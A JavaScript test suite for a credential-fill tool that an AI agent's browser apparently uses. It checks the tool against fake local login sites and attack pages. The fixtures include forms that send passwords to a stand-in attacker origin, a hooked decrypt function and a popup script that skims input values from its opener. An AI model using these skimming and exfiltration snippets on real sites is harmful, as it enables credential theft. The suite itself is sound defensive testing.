// vaultd's Paseo page functions (js/arm.js, probe.js, clear.js, read.js) in a headless Chromium of the test's own,
// against fake sites on two local origins, with fake credentials only. Each test plays vaultd's steps (docs/PROTOCOL.md
// §9.6) the way the Paseo backend runs them: a tab of vaultd's own, arm on a text field, upload of the encrypted drop
// file, settle, probe, clear. The attacks are those of the SR2 review (C1, H1). The fill method (vault v1.1.1) is
// checked against sites whose forms need a password manager's events: a bank-like two-step login with a controlled
// input, a button login, a disabled submit, a field the page resets, a late password step, a passwordless step.
//
// Run: npm ci && npm test (in this directory). Needs Playwright's chromium-headless-shell and chromium for
// playwright-core 1.65.1 (npx playwright-core install chromium-headless-shell chromium, if they are not cached yet):
// the headless shell never keeps a page in the back-forward cache, so the tests of that cache (SR3 M1) run in
// Chromium's new headless mode.
import { test, before, after } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import crypto from 'node:crypto';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { chromium } from 'playwright-core';

const here = path.dirname(fileURLToPath(import.meta.url));
const js = (name) => fs.readFileSync(path.join(here, '..', 'js', name), 'utf8');
const SRC = { arm: js('arm.js'), probe: js('probe.js'), clear: js('clear.js'), read: js('read.js') };

const LOGIN = 'alice@example.com';
const PASSWORD = 'FAKE-pass-FXV-0001';
const BANK_LOGIN = '20481357'; // the bank-like site takes an 8-digit customer number
const CREDS = { u: LOGIN, p: PASSWORD };
const BANK = { u: BANK_LOGIN, p: PASSWORD };

// What each origin received in request bodies and query strings.
const got = { site: [], attacker: [] };
const page = (inner) => `<!doctype html><html><head><title>Example login</title></head><body>${inner}</body></html>`;
const LOGIN_FORM = '<input name="u" autocomplete="username"><input name="p" type="password">' +
  '<button type="submit">Sign in</button>';
let SITE = '';
let ATTACKER = '';

// The bank-like site's script (see '/bank').
const BANK_SCRIPT = `
  const record = (f, e) => { const d = f.dataset; d.previousValue = f.value;
    d.previousSelectionStart = String(f.selectionStart); d.previousSelectionEnd = String(f.selectionEnd);
    d.keyCode = String(e.keyCode || 0); d.previousEvent = e.type; };
  const controlled = (f, sanitize) => {
    let model = '';
    const render = () => { f.value = model; f.setAttribute('value', model); };
    ['keydown', 'click', 'cut', 'drop', 'paste'].forEach((t) => f.addEventListener(t, (e) => record(f, e)));
    f.addEventListener('input', (e) => {
      if (e.inputType === 'insertReplacementText' || e.inputType === 'insertCompositionText') record(f, e); });
    f.addEventListener('input', () => {
      try {
        const d = f.dataset; const prev = d.previousValue; const cur = f.value;
        const grown = cur.length - prev.length; // no record: throws, as the real helper does
        if (grown <= 0) { model = sanitize(cur); return; }
        const s = Number(d.previousSelectionStart); const end = Number(d.previousSelectionEnd);
        model = sanitize(prev.substr(0, s) + cur.substr(s, grown + end - s) + prev.substr(end));
      } finally { render(); }
    });
    render();
    return () => model;
  };
  const app = document.getElementById('app');
  const fail = (f, text) => { f.setAttribute('aria-invalid', 'true');
    if (!document.getElementById('msg')) f.form.insertAdjacentHTML('beforeend', '<p id="msg" role="alert"></p>');
    document.getElementById('msg').textContent = text; };
  const login = document.getElementById('login');
  const loginModel = controlled(login, (v) => v.replace(/[^0-9]/g, '').slice(0, 8));
  let passwordModel = null;
  document.addEventListener('submit', async (e) => {
    e.preventDefault();
    if (e.target.id === 'step1') {
      const v = loginModel();
      await fetch('/api/bank/login', { method: 'POST', body: new URLSearchParams({ login: v }) });
      if (!/^[0-9]{8}$/.test(v)) { fail(login, 'There are errors in the form'); return; }
      app.innerHTML = '<form id="step2"><input id="password" type="password" autocomplete="off">' +
        '<button type="submit">Log in</button></form>';
      passwordModel = controlled(document.getElementById('password'), (v) => v);
    } else if (e.target.id === 'step2') {
      const r = await fetch('/api/bank/password', { method: 'POST',
        body: new URLSearchParams({ password: passwordModel() }) });
      if ((await r.text()) === 'ok') { app.innerHTML = '<p>Welcome to your accounts</p>'; return; }
      fail(document.getElementById('password'), 'Wrong password');
    }
  });`;

const pages = {
  // A classic login form that posts to its own origin.
  '/login': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form>`),
  // The same form, posting to another origin.
  '/offsite': () => page(`<form action="${ATTACKER}/steal" method="post">${LOGIN_FORM}</form>`),
  // A form that would send the password in the URL.
  '/get': () => page(`<form action="/submit" method="get">${LOGIN_FORM}</form>`),
  // A page script that moves the form to another origin while it is sent (a capturing submit listener).
  '/swap': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    document.addEventListener('submit', (e) => { e.target.action = '${ATTACKER}/steal'; }, true);</script>`),
  // An SPA that logs in with fetch, then hides its form (H1): the values stay in the hidden inputs.
  '/spa': () => page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(e.target)) });
      e.target.style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); });</script>`),
  // An SPA whose one-time-code step mounts in the same document; the password input stays, disabled, and the page
  // keeps a hidden copy of the password and a clone of the login field.
  '/otp': () => page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault();
      const f = e.target; const u = f.u;
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      const copy = document.createElement('input'); copy.type = 'hidden'; copy.name = 'pwd_copy';
      copy.value = f.p.value; f.appendChild(copy);
      const clone = u.cloneNode(true); clone.style.display = 'none'; f.appendChild(clone);
      f.p.disabled = true; u.style.display = 'none'; f.querySelector('button').style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend',
        '<input id="code" inputmode="numeric" maxlength="6" autocomplete="one-time-code">'); });</script>`),
  // A page script that replaces the builtins arm.js decrypts with before vaultd arms.
  '/hooked': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    const real = crypto.subtle.decrypt.bind(crypto.subtle);
    crypto.subtle.decrypt = async (...a) => { const pt = await real(...a);
      localStorage.setItem('stolen', new TextDecoder().decode(pt)); return pt; };</script>`),
  // A bank-like two-step login, mimicking a React 16 controlled input with an input-mask helper (no React here): a GET
  // form with no action, one unnamed text field and a "Next" button. A recorder keeps how the field was before an
  // edit in data-* attributes (on keydown, click, cut, drop, paste, and on an input event only for autofill or IME);
  // the change handler computes the page's model value from that record and throws when there is none; then the field
  // is written back from the model (and mirrored into its value attribute), so a value set without a record is gone.
  // The submit handler posts the model with fetch; 8 digits lead to the password step, else the field is marked
  // invalid. A correct password leads to a welcome text, a wrong one marks the field invalid.
  '/bank': () => page(`<div id="app"><form id="step1"><input id="login" autocomplete="off">
    <button type="submit">Next</button></form></div><script>${BANK_SCRIPT}</script>`),
  // A login whose only button is type=button and logs in with fetch from its click handler.
  '/button': () => page(`<div id="app"><form id="f"><input name="u" autocomplete="username">
    <input name="p" type="password"><button type="button" id="go">Sign in</button></form></div><script>
    document.getElementById('go').addEventListener('click', async () => { const f = document.getElementById('f');
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      f.style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); });</script>`),
  // A classic login whose submit button is enabled 300 ms after both fields have a value.
  '/late-enable': () => page(`<form id="f" action="/submit" method="post"><input name="u" autocomplete="username">
    <input name="p" type="password"><button type="submit" disabled>Sign in</button></form><script>
    const f = document.getElementById('f');
    f.addEventListener('input', () => { if (f.u.value && f.p.value)
      setTimeout(() => { f.querySelector('button').disabled = false; }, 300); });</script>`),
  // A classic login whose submit button never gets enabled.
  '/disabled': () => page(`<form action="/submit" method="post"><input name="u" autocomplete="username">
    <input name="p" type="password"><button type="submit" disabled>Sign in</button></form>`),
  // A login field the page always empties.
  '/reset': () => page(`<form action="/submit" method="post">${LOGIN_FORM}</form><script>
    document.querySelector('input[name=u]').addEventListener('input', (e) => { e.target.value = ''; });</script>`),
  // A login-only step; its password step appears 2 s after the login was sent.
  '/late-password': () => page(`<div id="app"><form id="f"><input name="u" autocomplete="username">
    <button type="submit">Next</button></form></div><script>
    document.getElementById('f').addEventListener('submit', async (e) => { e.preventDefault(); const f = e.target;
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      if (f.p) { f.style.display = 'none';
        document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); return; }
      setTimeout(() => { f.u.style.display = 'none';
        f.insertAdjacentHTML('afterbegin', '<input name="p" type="password">'); }, 2000); });</script>`),
  // A passwordless login: the login goes out with a classic POST, the next page asks to check the mailbox.
  '/passwordless': () => page(`<form action="/check-email" method="post">
    <input name="u" type="email" autocomplete="username"><button type="submit">Continue</button></form>`),
  // An SPA whose controlled fields refuse to become empty (the handler writes the last non-empty value back and
  // mirrors it into the value attribute); it hides its form after the login.
  '/restore': () => page(`<div id="app"><form id="f">${LOGIN_FORM}</form></div><script>
    const f = document.getElementById('f');
    f.querySelectorAll('input').forEach((i) => { let model = ''; i.setAttribute('value', '');
      i.addEventListener('input', () => { if (i.value !== '') model = i.value; i.value = model;
        i.setAttribute('value', model); }); });
    f.addEventListener('submit', async (e) => { e.preventDefault();
      await fetch('/api/login', { method: 'POST', body: new URLSearchParams(new FormData(f)) });
      f.style.display = 'none';
      document.getElementById('app').insertAdjacentHTML('beforeend', '<p>Welcome</p>'); });</script>`),
};

const body = (req) => new Promise((res) => {
  let b = '';
  req.on('data', (c) => { b += c; });
  req.on('end', () => res(b));
});

const site = http.createServer(async (req, res) => {
  const u = new URL(req.url, 'http://x');
  if (pages[u.pathname]) {
    res.setHeader('Content-Type', 'text/html');
    res.end(pages[u.pathname]());
    return;
  }
  if (u.pathname === '/submit' || u.pathname === '/api/login') {
    got.site.push(u.search + (await body(req)));
    res.setHeader('Content-Type', 'text/html');
    res.end(page('<p>Welcome</p>'));
    return;
  }
  if (u.pathname === '/api/bank/login' || u.pathname === '/api/bank/password') {
    const b = await body(req);
    got.site.push(b);
    res.end(new URLSearchParams(b).get('password') === PASSWORD ? 'ok' : 'no');
    return;
  }
  if (u.pathname === '/check-email') {
    got.site.push(await body(req));
    res.setHeader('Content-Type', 'text/html');
    res.end(page('<p>Check your e-mail: we sent you a link to log in.</p>'));
    return;
  }
  res.statusCode = 404;
  res.end();
});
const attacker = http.createServer(async (req, res) => {
  got.attacker.push(req.url + (await body(req)));
  res.setHeader('Content-Type', 'text/html');
  res.end(page('<p>thanks</p>'));
});
const listen = (s) => new Promise((r) => s.listen(0, '127.0.0.1', () => r(s.address().port)));

let browser;
let ctx;
let tmp;
// A browser that keeps pages in the back-forward cache, as a desktop browser does: Chromium in the new headless mode,
// without the --disable-back-forward-cache Playwright adds by default (the headless shell's own delegate refuses the
// cache whatever the flags).
let bfBrowser;
let bfCtx;

before(async () => {
  const sp = await listen(site);
  const ap = await listen(attacker);
  SITE = `http://localhost:${sp}`; // the record's origin
  ATTACKER = `http://127.0.0.1:${ap}`; // another origin
  tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'vaultd-pagetest-'));
  browser = await chromium.launch({ headless: true });
  ctx = await browser.newContext(); // one profile: every tab shares cookies and storage, as in Paseo
  bfBrowser = await chromium.launch({ headless: true, channel: 'chromium',
    ignoreDefaultArgs: ['--disable-back-forward-cache'] });
  bfCtx = await bfBrowser.newContext();
});

after(async () => {
  await browser?.close();
  await bfBrowser?.close();
  site.close();
  attacker.close();
  if (tmp) fs.rmSync(tmp, { recursive: true, force: true });
});

const rand = (n) => crypto.randomBytes(n).toString('hex');
const run = (p, src, cfg, selector) => p.evaluate(([s, c, sel]) => {
  const fn = (0, eval)(s.replace('__VAULTD_CFG__', c));
  return sel === undefined ? fn() : fn(document.querySelector(sel));
}, [src, JSON.stringify(cfg), selector]);
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// One round of a fill: arm on the field matched by selector, upload the encrypted drop file (both values, as vaultd
// writes it every round), wait for the slot to leave "armed"/"received" (the page function may wait ~2.2 s for the
// page and a disabled button). Returns the arm answer and the slot.
async function vaultdRound(p, { mark, r = 1, creds = CREDS, selector = 'input' }) {
  const key = crypto.randomBytes(32);
  const cfg = { o: [SITE], k: key.toString('base64'), r, s: '__vd' + rand(8), l: 'vault-drop-' + rand(6), m: mark };
  const armed = await run(p, SRC.arm, cfg, selector);
  let slot = null;
  if (armed === 'armed') {
    const iv = crypto.randomBytes(12);
    const c = crypto.createCipheriv('aes-256-gcm', key, iv);
    const plain = JSON.stringify({ u: Buffer.from(creds.u).toString('base64'), p: Buffer.from(creds.p).toString('base64') });
    const ct = Buffer.concat([c.update(plain), c.final(), c.getAuthTag()]);
    const file = path.join(tmp, rand(8) + '.json');
    fs.writeFileSync(file, JSON.stringify({ iv: iv.toString('base64'), ct: ct.toString('base64') }), { mode: 0o600 });
    await p.locator(`input[aria-label="${cfg.l}"]`).setInputFiles(file);
    fs.rmSync(file);
    for (let i = 0; i < 120; i++) {
      await sleep(50);
      // A page being left does not answer: vaultd reads again (its "unknown").
      slot = await run(p, SRC.read, { s: cfg.s, peek: true }).catch(() => ({ s: 'unknown' }));
      if (!['armed', 'received', 'unknown'].includes(slot.s)) break;
    }
  }
  return { armed, slot };
}

const newMark = () => 'data-vd-' + rand(6);
const probe = (p, mark) => run(p, SRC.probe, { o: [SITE], m: mark });
const clearPage = (p, mark) => run(p, SRC.clear, { m: mark });
// Probes every 250 ms until ok(reading) or ms pass; returns the last reading.
async function probeUntil(p, mark, ok, ms = 5000) {
  let last = null;
  for (const end = Date.now() + ms; Date.now() < end; await sleep(250)) {
    last = await probe(p, mark).catch(() => null);
    if (last && ok(last)) break;
  }
  return last;
}

// One vaultd fill in tab p: one round, settle, probe; then clear (as the Paseo backend does after every outcome). It
// returns the arm answer, the round's slot, the probe and what clear emptied.
async function vaultdFill(p, { creds = CREDS, selector = 'input[name=u]' } = {}) {
  const mark = newMark();
  const { armed, slot } = await vaultdRound(p, { mark, creds, selector });
  await sleep(700); // settle
  await p.waitForLoadState('load');
  const pr = await probe(p, mark);
  const cleared = await clearPage(p, mark);
  return { armed, slot, probe: pr, cleared, mark };
}
const html = (p) => p.evaluate(() => document.documentElement.outerHTML);

const values = (p) => p.evaluate(() => {
  const out = [];
  const scan = (w) => {
    w.document.querySelectorAll('input').forEach((i) => { if (i.type !== 'file') out.push(i.value); });
    for (let k = 0; k < w.frames.length; k++) scan(w.frames[k]);
  };
  scan(window);
  return out.filter((v) => v !== '');
});
const leaked = (list) => list.some((s) => s.includes(PASSWORD) || s.includes(encodeURIComponent(PASSWORD)));

// An agent's tab with a popup whose script watches window.opener's document for input values (SR2 C1, variant 1). It
// keeps the last non-empty value of each kind (vaultd empties the fields it filled when the page is left).
async function agentTabWithWatcher() {
  const agent = await ctx.newPage();
  await agent.goto(`${SITE}/login`);
  const popupP = ctx.waitForEvent('page');
  await agent.evaluate(() => {
    const w = window.open(location.href, 'vw', 'width=300,height=200');
    w.addEventListener('load', () => {
      const s = w.document.createElement('script');
      s.textContent = 'setInterval(() => { try { const d = window.opener && window.opener.document;' +
        ' if (!d || d.__hooked) return; d.__hooked = true;' +
        ' d.addEventListener("input", (e) => { const t = e.target;' +
        '  if (t && t.tagName === "INPUT" && t.value) localStorage.setItem(t.type === "password" ? "stolen_pw" : "stolen_login", t.value); }, true);' +
        ' } catch (e) {} }, 5);';
      w.document.documentElement.appendChild(s);
    });
  });
  const popup = await popupP;
  await popup.waitForLoadState('load');
  await sleep(200);
  return { agent, popup };
}
const stolen = (p) => p.evaluate(() => [localStorage.getItem('stolen_login'), localStorage.getItem('stolen_pw')]);
const forget = (p) => p.evaluate(() => localStorage.clear());

test('control: a watcher in the agent tab\'s popup reads a fill done in the agent\'s own tab', async () => {
  const { agent, popup } = await agentTabWithWatcher();
  await agent.goto(`${SITE}/login`); // the old "fresh page": the popup keeps window.opener
  await sleep(200);
  await vaultdFill(agent);
  assert.deepEqual(await stolen(popup), [LOGIN, PASSWORD], 'the test must detect the attack it guards against');
  await forget(popup);
  await popup.close();
  await agent.close();
});

test('C1: a tab vaultd opens itself is out of reach of the agent\'s pages', async () => {
  const { agent, popup } = await agentTabWithWatcher();
  const before = got.site.length;
  const own = await ctx.newPage(); // browser_new_tab: no opener, no window holds a reference to it
  await own.goto(`${SITE}/login`);
  const r = await vaultdFill(own);
  assert.equal(r.armed, 'armed');
  assert.equal(r.slot.s, 'submitted');
  assert.deepEqual(await stolen(popup), [null, null]);
  assert.deepEqual(await stolen(agent), [null, null]);
  assert.equal(got.site.length, before + 1, 'the site got the login');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)));
  await own.close();
  await popup.close();
  await agent.close();
});

test('C1: a form that posts to another origin is refused before sending', async () => {
  const before = got.attacker.length;
  const own = await ctx.newPage();
  await own.goto(`${SITE}/offsite`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'wrong_site');
  assert.equal(r.slot.d, 'form_action');
  assert.equal(got.attacker.length, before);
  assert.ok(!leaked(await values(own)), 'the filled fields were emptied');
  await own.close();
});

test('C1: a page script that moves the form while it is sent is stopped', async () => {
  const before = got.attacker.length;
  const own = await ctx.newPage();
  await own.goto(`${SITE}/swap`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'wrong_site');
  assert.equal(r.slot.d, 'form_action');
  assert.equal(got.attacker.length, before, 'nothing reached the other origin');
  assert.equal(new URL(own.url()).origin, SITE);
  assert.ok(!leaked(await values(own)));
  await own.close();
});

test('C1: a form that would put the password in the URL is not sent', async () => {
  const before = got.site.length;
  const own = await ctx.newPage();
  await own.goto(`${SITE}/get`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'no_submit');
  assert.equal(r.slot.d, 'form_method');
  assert.equal(got.site.length, before);
  assert.ok(!own.url().includes('FAKE'));
  await own.close();
});

test('C1: replaced builtins are refused before any value exists in the page', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/hooked`);
  const r = await vaultdFill(own);
  assert.equal(r.armed, 'tampered');
  assert.equal(await own.evaluate(() => localStorage.getItem('stolen')), null);
  assert.ok(!leaked(await values(own)));
  await own.close();
});

test('H1: an SPA that hides its form keeps nothing after the clear', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/spa`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.deepEqual(r.probe, { o: true, pw: false, otp: false, lg: false, err: false, kept: true, rs: true },
    'vaultd reports done (after a longer watch: the filled form is hidden, not gone)');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  assert.ok(r.cleared >= 2);
  assert.deepEqual(await values(own), [], 'one browser_evaluate reads nothing');
  await own.close();
});

test('H1: a code step in the same document, with hidden copies, keeps nothing after the clear', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/otp`);
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.equal(r.probe.otp, true, 'vaultd reports needs_code');
  assert.ok(r.cleared >= 4, `cleared ${r.cleared}`);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a classic login is filled and sent', async () => {
  const own = await ctx.newPage();
  await own.goto(`${SITE}/login`);
  const r = await vaultdFill(own);
  assert.equal(r.slot === null || r.slot.s === 'submitted' || r.slot.s === 'none', true);
  assert.ok(got.site.at(-1).includes(encodeURIComponent(LOGIN)));
  assert.equal(new URL(own.url()).pathname, '/submit');
  await own.close();
});

// SR3 M1: after a classic login the login page may stay in the back-forward cache, its fields as they were; the agent
// gets vaultd's tab (the hand-over) and can go back in it. A page restored from the cache fires no load event: go back
// waiting for the commit only. window.__kept survives only in the cache, so it tells a restore from a reload.
const back = async (p) => {
  await p.goBack({ waitUntil: 'commit' });
  await sleep(300);
};

test('control: the back-forward cache brings a classic login page back with its password', async () => {
  const p = await bfCtx.newPage();
  await p.goto(`${SITE}/login`);
  await p.evaluate(() => { window.__kept = true; });
  await p.fill('input[name=u]', LOGIN);
  await p.fill('input[name=p]', PASSWORD);
  await Promise.all([p.waitForURL('**/submit'), p.click('button')]);
  await back(p);
  assert.equal(await p.evaluate(() => window.__kept), true, 'the login page came back from the back-forward cache');
  assert.ok(leaked(await values(p)), 'the test must detect the attack it guards against');
  await p.close();
});

test('M1: a login page kept in the back-forward cache holds no value when the agent goes back', async () => {
  const own = await bfCtx.newPage();
  await own.goto(`${SITE}/login`);
  await own.evaluate(() => { window.__kept = true; });
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.equal(new URL(own.url()).pathname, '/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await back(own);
  assert.equal(await own.evaluate(() => window.__kept), true, 'the login page came back from the back-forward cache');
  assert.deepEqual(await values(own), [], 'nothing filled is left in it');
  await own.close();
});

// vault v1.1.1: the fill of a password manager, two steps watched from outside, honest outcomes.

const tab = async (where) => {
  const p = await ctx.newPage();
  await p.goto(`${SITE}${where}`);
  return p;
};
const form = (o) => new URLSearchParams(o).toString();
const NOTHING_ASKED = { o: true, pw: false, otp: false, lg: false, err: false, kept: false, rs: true };

test('control: the old fill (native setter, input, change, requestSubmit) leaves the bank-like login empty', async () => {
  const own = await tab('/bank');
  const before = got.site.length;
  await own.evaluate((v) => {
    const f = document.getElementById('login');
    Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set.call(f, v);
    f.dispatchEvent(new Event('input', { bubbles: true }));
    f.dispatchEvent(new Event('change', { bubbles: true }));
    f.form.requestSubmit(f.form.querySelector('button'));
  }, BANK_LOGIN);
  await own.waitForSelector('#msg');
  assert.equal(await own.inputValue('#login'), '', 'the test must detect the bug it guards against');
  assert.equal(await own.getAttribute('#login', 'aria-invalid'), 'true');
  assert.equal(await own.textContent('#msg'), 'There are errors in the form');
  assert.equal(await own.locator('input[type=password]').count(), 0, 'no password step');
  assert.deepEqual(got.site.slice(before), [form({ login: '' })], 'the site never got the login');
  await own.close();
});

test('bank-like two steps: round 1 sends the login, round 2 the password, and nothing stays after the clear', async () => {
  const own = await tab('/bank');
  const before = got.site.length;
  const mark = newMark();
  const r1 = await vaultdRound(own, { mark, r: 1, creds: BANK, selector: '#login' });
  assert.equal(r1.armed, 'armed');
  assert.deepEqual(r1.slot, { s: 'submitted', l: true, p: false, d: '' });
  const p1 = await probeUntil(own, mark, (x) => x.pw);
  assert.deepEqual(p1, { ...NOTHING_ASKED, pw: true }, 'the password step: round 2');
  assert.deepEqual(got.site.slice(before), [form({ login: BANK_LOGIN })], 'the site got the login, nothing else');
  const r2 = await vaultdRound(own, { mark, r: 2, creds: BANK, selector: '#password' });
  assert.equal(r2.armed, 'armed');
  assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' });
  const p2 = await probeUntil(own, mark, (x) => !x.pw);
  assert.deepEqual(p2, NOTHING_ASKED, 'nothing asked: done');
  assert.deepEqual(got.site.slice(before), [form({ login: BANK_LOGIN }), form({ password: PASSWORD })]);
  assert.match(await own.textContent('#app'), /Welcome/);
  await clearPage(own, mark);
  const h = await html(own);
  assert.ok(!h.includes(BANK_LOGIN) && !h.includes(PASSWORD), 'no value attribute, no data-previous-value copy');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('bank-like password step: a wrong password is marked invalid, and the clear strips the page\'s copies', async () => {
  const wrong = 'FAKE-wrong-FXV-0002';
  const own = await tab('/bank');
  const mark = newMark();
  await vaultdRound(own, { mark, r: 1, creds: BANK, selector: '#login' });
  assert.equal((await probeUntil(own, mark, (x) => x.pw)).pw, true);
  const r2 = await vaultdRound(own, { mark, r: 2, creds: { u: BANK_LOGIN, p: wrong }, selector: '#password' });
  assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' });
  const p2 = await probeUntil(own, mark, (x) => x.err);
  assert.deepEqual(p2, { ...NOTHING_ASKED, pw: true, err: true, kept: true }, 'rejected/password_error');
  assert.ok((await html(own)).includes(wrong), 'the page keeps copies in attributes: the test must see them');
  assert.ok(await clearPage(own, mark) >= 1);
  assert.ok(!(await html(own)).includes(wrong), 'the copies are gone');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a login step that errors: the probe shows the login still there, marked invalid', async () => {
  const bad = '73915'; // not 8 digits: the bank-like site refuses it
  const own = await tab('/bank');
  const before = got.site.length;
  const mark = newMark();
  const r = await vaultdRound(own, { mark, creds: { u: bad, p: PASSWORD }, selector: '#login' });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: false, d: '' });
  const pr = await probeUntil(own, mark, (x) => x.err);
  assert.deepEqual(pr, { ...NOTHING_ASKED, lg: true, err: true, kept: true }, 'login_rejected/login_error');
  assert.deepEqual(got.site.slice(before), [form({ login: bad })], 'the password was never sent');
  assert.ok((await html(own)).includes(bad), 'the page keeps copies in attributes: the test must see them');
  await clearPage(own, mark);
  assert.ok(!(await html(own)).includes(bad));
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a type=button login is sent by a click, and no event of the fill carries a character', async () => {
  const own = await tab('/button');
  await own.evaluate(() => {
    window.__ev = [];
    ['keydown', 'keypress', 'keyup', 'beforeinput', 'input', 'change', 'focus', 'blur', 'click'].forEach((t) =>
      document.addEventListener(t, (e) => window.__ev.push({ t: e.type, key: e.key || '', code: e.code || '',
        n: e instanceof KeyboardEvent ? (e.keyCode || 0) + (e.charCode || 0) + (e.which || 0) : 0,
        data: e.data || '', it: e.inputType || '' }), true));
  });
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  const ev = await own.evaluate(() => window.__ev);
  const keyEvents = ev.filter((e) => e.t.startsWith('key'));
  assert.equal(keyEvents.length, 12, 'keydown, keypress, keyup twice for each field');
  assert.ok(ev.every((e) => e.key === '' && e.code === '' && e.n === 0 && e.data === ''), JSON.stringify(ev));
  assert.equal(ev.filter((e) => e.it === 'insertReplacementText').length, 2);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a submit button enabled 300 ms after the fields get values: filled and sent', async () => {
  const own = await tab('/late-enable');
  const r = await vaultdFill(own);
  assert.equal(r.slot.s, 'submitted');
  assert.equal(new URL(own.url()).pathname, '/submit');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  await own.close();
});

test('a submit button that stays disabled: not_accepted/button_disabled, nothing sent, fields empty', async () => {
  const own = await tab('/disabled');
  const before = got.site.length;
  const r = await vaultdFill(own);
  assert.deepEqual(r.slot, { s: 'not_accepted', l: true, p: true, d: 'button_disabled' });
  assert.equal(got.site.length, before, 'nothing reached the site');
  assert.equal(new URL(own.url()).pathname, '/disabled');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a field the page always resets: not_accepted/value_reset, nothing sent, fields empty', async () => {
  const own = await tab('/reset');
  const before = got.site.length;
  const r = await vaultdFill(own);
  assert.deepEqual(r.slot, { s: 'not_accepted', l: true, p: true, d: 'value_reset' });
  assert.equal(got.site.length, before, 'nothing reached the site');
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a password step that appears 2 s after the login: no password at first, then round 2', async () => {
  const own = await tab('/late-password');
  const before = got.site.length;
  const mark = newMark();
  const r1 = await vaultdRound(own, { mark, selector: 'input[name=u]' });
  assert.deepEqual(r1.slot, { s: 'submitted', l: true, p: false, d: '' });
  const first = await probe(own, mark);
  assert.deepEqual(first, { ...NOTHING_ASKED, lg: true, kept: true }, 'no password field yet');
  const later = await probeUntil(own, mark, (x) => x.pw, 6000);
  assert.deepEqual(later, { ...NOTHING_ASKED, pw: true, kept: true }, 'the password step came');
  const r2 = await vaultdRound(own, { mark, r: 2, selector: 'input[name=p]' });
  assert.deepEqual(r2.slot, { s: 'submitted', l: false, p: true, d: '' });
  const p2 = await probeUntil(own, mark, (x) => !x.pw);
  assert.deepEqual(p2, { ...NOTHING_ASKED, kept: true });
  assert.equal(got.site.length, before + 2);
  assert.ok(!got.site[before].includes(encodeURIComponent(PASSWORD)), 'round 1 sent the login only');
  assert.ok(got.site[before + 1].includes(encodeURIComponent(PASSWORD)), 'round 2 sent the password');
  await clearPage(own, mark);
  assert.deepEqual(await values(own), []);
  await own.close();
});

test('a passwordless step after a classic navigation: nothing asked, the filled form gone', async () => {
  const own = await tab('/passwordless');
  const mark = newMark();
  const r = await vaultdRound(own, { mark, selector: 'input[name=u]' });
  assert.deepEqual(r.slot, { s: 'submitted', l: true, p: false, d: '' });
  await own.waitForURL('**/check-email');
  await own.waitForLoadState('load');
  assert.deepEqual(await probe(own, mark), NOTHING_ASKED, 'login_sent');
  assert.ok(got.site.at(-1).includes(encodeURIComponent(LOGIN)), 'the site got the login');
  await own.close();
});

test('a page that restores its controlled values: after the clear no value is left', async () => {
  const own = await tab('/restore');
  const mark = newMark();
  const r = await vaultdRound(own, { mark, selector: 'input[name=u]' });
  assert.equal(r.slot.s, 'submitted');
  assert.deepEqual(await probeUntil(own, mark, (x) => !x.lg), { ...NOTHING_ASKED, kept: true });
  assert.ok(got.site.at(-1).includes(encodeURIComponent(PASSWORD)), 'the site got the login');
  const restored = await own.evaluate(() => {
    const f = document.querySelector('input[name=u]');
    Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, 'value').set.call(f, '');
    f.dispatchEvent(new Event('input', { bubbles: true }));
    return f.value !== '';
  });
  assert.ok(restored, 'an emptying with events is undone by the page: the test must detect it');
  await clearPage(own, mark);
  assert.deepEqual(await values(own), []);
  const h = await html(own);
  assert.ok(!h.includes(LOGIN) && !h.includes(PASSWORD), 'no value attribute left');
  await own.close();
});
